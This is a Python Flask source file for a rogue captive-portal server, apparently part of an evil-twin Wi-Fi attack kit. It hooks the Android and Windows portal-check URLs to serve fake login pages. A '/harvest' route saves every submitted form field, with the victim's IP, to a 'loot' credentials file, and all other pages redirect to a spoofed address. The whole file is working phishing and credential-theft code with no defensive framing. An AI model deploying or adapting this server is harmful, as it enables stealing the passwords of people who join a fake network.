from flask import Flask, render_template, request, redirect
import logging
import os

# This server runs on port 80 (or 8080 redirected to 80)
app = Flask(__name__)
log = logging.getLogger('werkzeug')
log.setLevel(logging.ERROR) # Quiet for sleek dashboard

# Shared results directory
LOOT_DIR = "/tmp/iamdns_loot"
os.makedirs(LOOT_DIR, exist_ok=True)

SPOOF_IP = "10.42.0.1"

@app.route('/')
@app.route('/index.html')
@app.route('/generate_204') # Android captive portal check
@app.route('/ncsi.txt')      # Windows captive portal check
def landing():
    scenario = os.environ.get("STRIKER_SCENARIO", "wifi")
    return render_template(f"portals/{scenario}.html")

@app.route('/harvest', methods=['POST'])
def harvest():
    data = request.form.to_dict()
    client_ip = request.remote_addr
    
    # Save loot
    with open(os.path.join(LOOT_DIR, "creds.txt"), "a") as f:
        f.write(f"[{client_ip}] {data}\n")
    
    # We could trigger a SocketIO event here from the main server if we bridge them
    # For now, we'll let the main server poll the LOOT_DIR
    
    return render_template("portals/success.html")

# Handle 404s by redirecting to portal (Captive style)
@app.errorhandler(404)
def page_not_found(e):
    return redirect(f"http://{SPOOF_IP}/")

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=8080)
